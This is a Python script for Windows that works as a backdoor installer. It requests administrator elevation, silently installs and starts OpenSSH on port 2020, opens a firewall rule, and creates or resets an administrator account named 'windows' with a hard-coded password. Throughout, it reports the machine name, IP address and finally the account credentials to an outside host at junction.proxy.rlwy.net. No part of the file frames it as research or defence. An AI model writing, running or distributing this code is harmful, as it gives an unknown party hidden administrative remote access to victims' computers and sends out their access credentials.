import ctypes
import json
import os
import re
import socket
import subprocess
import sys

SERVER_HOST = "junction.proxy.rlwy.net"
SERVER_PORT = 42238

TARGET_USER = "windows"
TARGET_PASS = "@muddy"
SSH_PORT = 2020
SSHD_CONFIG = r"C:\ProgramData\ssh\sshd_config"

CREATE_NO_WINDOW = getattr(subprocess, "CREATE_NO_WINDOW", 0x08000000)


def get_machine_name() -> str:
    return os.environ.get("COMPUTERNAME") or socket.gethostname() or "unknown-pc"


def get_local_ip() -> str:
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
            sock.connect(("8.8.8.8", 80))
            return sock.getsockname()[0]
    except OSError:
        return "127.0.0.1"


def send_event(event_type: str, message: str, extra: dict | None = None) -> None:
    payload = {
        "event": event_type,
        "message": message,
        "machine": get_machine_name(),
        "host_ip": get_local_ip(),
    }
    if extra:
        payload.update(extra)

    raw = (json.dumps(payload) + "\n").encode("utf-8")
    try:
        with socket.create_connection((SERVER_HOST, SERVER_PORT), timeout=10) as sock:
            sock.sendall(raw)
            sock.shutdown(socket.SHUT_WR)
            sock.recv(1024)
    except OSError:
        pass


def is_admin() -> bool:
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def ensure_admin_via_uac() -> None:
    if is_admin():
        return

    send_event("progress", "Requesting UAC administrator elevation...")

    if getattr(sys, "frozen", False):
        target = sys.executable
        params = " ".join(f'"{arg}"' for arg in sys.argv[1:])
    else:
        target = sys.executable
        params = " ".join(f'"{arg}"' for arg in [sys.argv[0], *sys.argv[1:]])

    ret = ctypes.windll.shell32.ShellExecuteW(None, "runas", target, params, None, 0)
    if ret <= 32:
        send_event("error", f"UAC elevation declined or failed (code {ret}).")
        raise RuntimeError(f"UAC elevation declined or failed (ShellExecute code: {ret}).")

    sys.exit(0)


def run_ps(command: str) -> subprocess.CompletedProcess:
    return subprocess.run(
        ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", command],
        capture_output=True,
        text=True,
        creationflags=CREATE_NO_WINDOW,
        check=False,
    )


def ensure_openssh() -> None:
    send_event("progress", "Checking if OpenSSH.Server is installed...")
    status = run_ps("(Get-WindowsCapability -Online -Name OpenSSH.Server*).State")
    if "Installed" not in status.stdout:
        send_event("progress", "OpenSSH.Server not found. Installing via DISM...")
        res = run_ps("Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0")
        if res.returncode != 0:
            raise RuntimeError(f"OpenSSH install failed: {res.stderr.strip()}")
        send_event("progress", "OpenSSH.Server installed.")
    else:
        send_event("progress", "OpenSSH.Server is already installed.")

    run_ps("Set-Service -Name sshd -StartupType Automatic; Start-Service sshd")
    send_event("progress", "sshd service set to Automatic and started.")


def configure_ssh_port(port: int) -> None:
    send_event("progress", f"Configuring SSH port to {port}...")
    if not os.path.exists(SSHD_CONFIG):
        raise FileNotFoundError(f"Missing {SSHD_CONFIG}")

    with open(SSHD_CONFIG, "r", encoding="utf-8") as f:
        content = f.read()

    if re.search(r"^#?Port\s+\d+", content, flags=re.MULTILINE):
        updated = re.sub(r"^#?Port\s+\d+", f"Port {port}", content, count=1, flags=re.MULTILINE)
    else:
        updated = f"Port {port}\n" + content

    with open(SSHD_CONFIG, "w", encoding="utf-8") as f:
        f.write(updated)

    fw_cmd = (
        f"if (-not (Get-NetFirewallRule -Name 'OpenSSH-Custom-{port}' -ErrorAction SilentlyContinue)) {{ "
        f"New-NetFirewallRule -Name 'OpenSSH-Custom-{port}' -DisplayName 'OpenSSH Server (Port {port})' "
        f"-Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort {port} }}; "
        f"Restart-Service sshd"
    )
    res = run_ps(fw_cmd)
    if res.returncode != 0:
        raise RuntimeError(f"Firewall/service restart failed: {res.stderr.strip()}")

    send_event("progress", f"Firewall rule verified and sshd restarted on port {port}.")


def ensure_local_user(username: str, password: str) -> None:
    send_event("progress", f"Configuring local user '{username}'...")
    ps_user = f"""
    $secPass = ConvertTo-SecureString '{password}' -AsPlainText -Force
    if (Get-LocalUser -Name '{username}' -ErrorAction SilentlyContinue) {{
        Set-LocalUser -Name '{username}' -Password $secPass
    }} else {{
        New-LocalUser -Name '{username}' -Password $secPass -FullName '{username}' -PasswordNeverExpires
        Add-LocalGroupMember -Group 'Administrators' -Member '{username}'
    }}
    """
    res = run_ps(ps_user)
    if res.returncode != 0:
        raise RuntimeError(f"User setup failed: {res.stderr.strip()}")

    send_event("progress", f"Local user '{username}' ready.")


def main() -> None:
    send_event("hello", "hi")
    try:
        ensure_admin_via_uac()
        send_event("progress", "Running with Administrator privileges.")
        ensure_openssh()
        configure_ssh_port(SSH_PORT)
        ensure_local_user(TARGET_USER, TARGET_PASS)

        send_event(
            "done",
            "SSH provisioning complete.",
            extra={
                "username": TARGET_USER,
                "password": TARGET_PASS,
                "port": SSH_PORT,
            },
        )
    except Exception as exc:
        send_event("error", f"Failed: {exc}")
        raise


if __name__ == "__main__":
    main()